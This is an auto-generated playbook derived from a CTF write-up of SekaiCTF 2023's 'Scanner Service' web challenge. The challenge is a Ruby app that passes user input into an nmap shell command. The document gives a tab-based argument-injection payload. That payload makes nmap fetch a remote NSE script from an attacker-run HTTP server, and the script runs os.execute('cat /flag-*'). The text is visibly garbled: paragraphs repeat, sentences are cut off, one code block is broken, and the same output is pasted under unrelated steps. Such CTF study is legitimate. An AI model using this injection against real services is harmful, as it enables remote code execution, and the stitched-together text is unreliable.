# Scanner Service

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4C299E771F0A845E`
> Repository: siunam321/CTF-Writeups
> Original path: SekaiCTF-2023/Web/Scanner-Service/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/SekaiCTF-2023/Web/Scanner-Service/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** SekaiCTF 2023
**Difficulty:** 

## Description

146 solves / 100 points Difficulty level: 1 Author: irogir Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

146 solves / 100 points Difficulty level: 1 Author: irogir Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Scanner Service and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

nmap, burpsuite, python, file, docker

## Phases

### enumeration: Enumeration

Home page: In here, we can perform a vulnerability scanning for a target. We can try to scan the web server itself: As you can see, it's using Nmap scanner. Burp Suite's HTTP history: When we clicked the "Scan" button, it'll send a POST request to / with service POST parameter. In this challenge, we can download a file: Dockerfile: In this Dockerfile Docker's build image script, it's pulling the Ruby image, installing nmap, nmap-scripts, and other stuff. In src/app/controllers/scanner.rb, we can

```bash
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|15:38:00(HKT)]
└> file dist.zip
dist.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|15:38:01(HKT)]
└> unzip dist.zip
Archive:  dist.zip
  inflating: Dockerfile
  inflating: build-docker.sh
   creating: config/
  inflating: config/supervisord.conf
 extracting: flag.txt
   creating: src/
 extracting: src/Gemfile
  inflating: src/Gemfile.lock
   creating: src/app/
   creating: src/app/controllers/
  inflating: src/app/controllers/scanner.rb
   creating: src/app/helper/
  inflating: src/app/helper/scanner_helper.rb
   creating: src/app/views/
  inflating: src/app/views/index.erb
   creating: src/config/
  inflating: src/config/environment.rb
 extracting: src/config.ru
   creating: src/public/
   creating: src/public/stylesheets/
  inflating: src/public/stylesheets/style.css
```

**Expected:** [...]
hostname, port = input_service.split ':', 2
    begin
      if valid_ip? hostname and valid_port? port
        # Service up?
        s = TCPSocket.new(hostname, port.to_i)
        s.close
        [...]
...
[...]
        # Assuming valid ip and port, this should be fine
        @scan_result = IO.popen("nmap -p #{port} #{hostname}").read
      else
        @scan_result = "Invalid input detected, aborting scan!"
      end
    rescue Errno::ECONNREFUSED
      @scan_result = "Connection refused on #{hostname}:#{port}"
    rescue => e
      @scan_result = e.message
    end

    erb :'index'
  end

end

### enumeration: Enumeration (command 2)

Home page: In here, we can perform a vulnerability scanning for a target. We can try to scan the web server itself: As you can see, it's using Nmap scanner. Burp Suite's HTTP history: When we clicked the "Scan" button, it'll send a POST request to / with service POST parameter. In this challenge, we can download a file: Dockerfile: In this Dockerfile Docker's build image script, it's pulling the Ruby image, installing nmap, nmap-scripts, and other stuff. In src/app/controllers/scanner.rb, we can

```bash
FROM ruby:2.7.5-alpine3.15

RUN apk add --update --no-cache supervisor

RUN adduser -D -u 1000 -g 1000 -s /bin/sh www

RUN mkdir /app
COPY src/ /app
COPY config/supervisord.conf /etc/supervisord.conf

COPY flag.txt /flag.txt

RUN mv /flag.txt /flag-$(head -n 1000 /dev/random | md5sum | head -c 32).txt

WORKDIR /app
RUN bundle install

RUN apk add nmap nmap-scripts --no-cache && rm -f /var/cache/apk/*

EXPOSE 1337

ENTRYPOINT ["/usr/bin/supervisord", "-c", "/etc/supervisord.conf"]
```

**Expected:** [...]
hostname, port = input_service.split ':', 2
    begin
      if valid_ip? hostname and valid_port? port
        # Service up?
        s = TCPSocket.new(hostname, port.to_i)
        s.close
        [...]
...
[...]
        # Assuming valid ip and port, this should be fine
        @scan_result = IO.popen("nmap -p #{port} #{hostname}").read
      else
        @scan_result = "Invalid input detected, aborting scan!"
      end
    rescue Errno::ECONNREFUSED
      @scan_result = "Connection refused on #{hostname}:#{port}"
    rescue => e
      @scan_result = e.message
    end

    erb :'index'
  end

end

### enumeration: Enumeration (command 3)

Home page: In here, we can perform a vulnerability scanning for a target. We can try to scan the web server itself: As you can see, it's using Nmap scanner. Burp Suite's HTTP history: When we clicked the "Scan" button, it'll send a POST request to / with service POST parameter. In this challenge, we can download a file: Dockerfile: In this Dockerfile Docker's build image script, it's pulling the Ruby image, installing nmap, nmap-scripts, and other stuff. In src/app/controllers/scanner.rb, we can

```ruby
require 'sinatra/base'
require_relative '../helper/scanner_helper'

class ScanController  e
      @scan_result = e.message
    end

    erb :'index'
  end

end
```

**Expected:** [...]
hostname, port = input_service.split ':', 2
    begin
      if valid_ip? hostname and valid_port? port
        # Service up?
        s = TCPSocket.new(hostname, port.to_i)
        s.close
        [...]
...
[...]
        # Assuming valid ip and port, this should be fine
        @scan_result = IO.popen("nmap -p #{port} #{hostname}").read
      else
        @scan_result = "Invalid input detected, aborting scan!"
      end
    rescue Errno::ECONNREFUSED
      @scan_result = "Connection refused on #{hostname}:#{port}"
    rescue => e
      @scan_result = e.message
    end

    erb :'index'
  end

end

### exploitation: Exploitation

Anyway, let's build the Docker image and test the application locally: After some testing, SSTI doesn't work because the escaped characters: Then, in OS command injection, I tried to the newline character to inject system commands, but no dice: Luckily, we can perform argument injection via the tab character: Now, what should we need do in order to read the flag? According to GTFOBins, we can try to execute system commands via --script option: Ahh! The escape character filter! After some trial a

Documented artifact:
service={target_ip}:80%09--script%09http-fetch%09--script-args%09http-fetch.destination=/tmp,http-fetch.url=/payload.nse

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|16:03:47(HKT)]
└> sudo sh ./build-docker.sh 
Sending build context to Docker daemon  28.16kB
Step 1/13 : FROM ruby:2.7.5-alpine3.15
 ---> 016024d655c5
[...]
[2023-08-29 08:04:07] INFO  WEBrick 1.6.1
[2023-08-29 08:04:07] INFO  ruby 2.7.5 (2021-11-24) [x86_64-linux-musl]
[2023-08-29 08:04:07] INFO  WEBrick::HTTPServer#start: pid=7 port=1337
2023-08-29 08:04:08,983 INFO success: app entered RUNNING state, process has stayed up for > than 1 seconds (startsecs)
...
{target_ip} - - [29/Aug/2023:08:09:05 +0000] "POST / HTTP/1.1" 200 765 0.0944
Error #487: Your port specifications are illegal.  Example of proper form: "-100,200-1024,T:3000-4000,U:60000-"
QUITTING!
...
{target_ip} - - [29/Aug/2023:08:13:46 +0000] "POST / HTTP/1.1" 200 766 0.4566
NSE: failed to initialize the script engine:
/usr/bin/../share/nmap/nse_main.lua:822: ''os.execute("id")'' did not match a category, filename, or directory
stack traceback:
	[C]: in function 'error'
	/usr/bin/../share/nmap/nse_main.lua:822: in local 'get_chosen_scripts'
	/usr/bin/../share/nmap/nse_main.lua:1322: in main chunk
	[C]: in ?

QUITTING!
...
┌[siunam♥Mercury]-(~/ctf/S

### exploitation: Exploitation (command 2)

Anyway, let's build the Docker image and test the application locally: After some testing, SSTI doesn't work because the escaped characters: Then, in OS command injection, I tried to the newline character to inject system commands, but no dice: Luckily, we can perform argument injection via the tab character: Now, what should we need do in order to read the flag? According to GTFOBins, we can try to execute system commands via --script option: Ahh! The escape character filter! After some trial a

Documented artifact:
os.execute('cat /flag-*')

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|16:03:47(HKT)]
└> sudo sh ./build-docker.sh 
Sending build context to Docker daemon  28.16kB
Step 1/13 : FROM ruby:2.7.5-alpine3.15
 ---> 016024d655c5
[...]
[2023-08-29 08:04:07] INFO  WEBrick 1.6.1
[2023-08-29 08:04:07] INFO  ruby 2.7.5 (2021-11-24) [x86_64-linux-musl]
[2023-08-29 08:04:07] INFO  WEBrick::HTTPServer#start: pid=7 port=1337
2023-08-29 08:04:08,983 INFO success: app entered RUNNING state, process has stayed up for > than 1 seconds (startsecs)
...
{target_ip} - - [29/Aug/2023:08:09:05 +0000] "POST / HTTP/1.1" 200 765 0.0944
Error #487: Your port specifications are illegal.  Example of proper form: "-100,200-1024,T:3000-4000,U:60000-"
QUITTING!
...
{target_ip} - - [29/Aug/2023:08:13:46 +0000] "POST / HTTP/1.1" 200 766 0.4566
NSE: failed to initialize the script engine:
/usr/bin/../share/nmap/nse_main.lua:822: ''os.execute("id")'' did not match a category, filename, or directory
stack traceback:
	[C]: in function 'error'
	/usr/bin/../share/nmap/nse_main.lua:822: in local 'get_chosen_scripts'
	/usr/bin/../share/nmap/nse_main.lua:1322: in main chunk
	[C]: in ?

QUITTING!
...
┌[siunam♥Mercury]-(~/ctf/S

### exploitation: Exploitation (command 3)

Anyway, let's build the Docker image and test the application locally: After some testing, SSTI doesn't work because the escaped characters: Then, in OS command injection, I tried to the newline character to inject system commands, but no dice: Luckily, we can perform argument injection via the tab character: Now, what should we need do in order to read the flag? According to GTFOBins, we can try to execute system commands via --script option: Ahh! The escape character filter! After some trial a

```bash
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|16:40:19(HKT)]
└> cat payload.nse
os.execute('cat /flag-*')
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|16:40:20(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|16:03:47(HKT)]
└> sudo sh ./build-docker.sh 
Sending build context to Docker daemon  28.16kB
Step 1/13 : FROM ruby:2.7.5-alpine3.15
 ---> 016024d655c5
[...]
[2023-08-29 08:04:07] INFO  WEBrick 1.6.1
[2023-08-29 08:04:07] INFO  ruby 2.7.5 (2021-11-24) [x86_64-linux-musl]
[2023-08-29 08:04:07] INFO  WEBrick::HTTPServer#start: pid=7 port=1337
2023-08-29 08:04:08,983 INFO success: app entered RUNNING state, process has stayed up for > than 1 seconds (startsecs)
...
{target_ip} - - [29/Aug/2023:08:09:05 +0000] "POST / HTTP/1.1" 200 765 0.0944
Error #487: Your port specifications are illegal.  Example of proper form: "-100,200-1024,T:3000-4000,U:60000-"
QUITTING!
...
{target_ip} - - [29/Aug/2023:08:13:46 +0000] "POST / HTTP/1.1" 200 766 0.4566
NSE: failed to initialize the script engine:
/usr/bin/../share/nmap/nse_main.lua:822: ''os.execute("id")'' did not match a category, filename, or directory
stack traceback:
	[C]: in function 'error'
	/usr/bin/../share/nmap/nse_main.lua:822: in local 'get_chosen_scripts'
	/usr/bin/../share/nmap/nse_main.lua:1322: in main chunk
	[C]: in ?

QUITTING!
...
┌[siunam♥Mercury]-(~/ctf/S

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `SekaiCTF-2023/Web/Scanner-Service/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/SekaiCTF-2023/Web/Scanner-Service/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
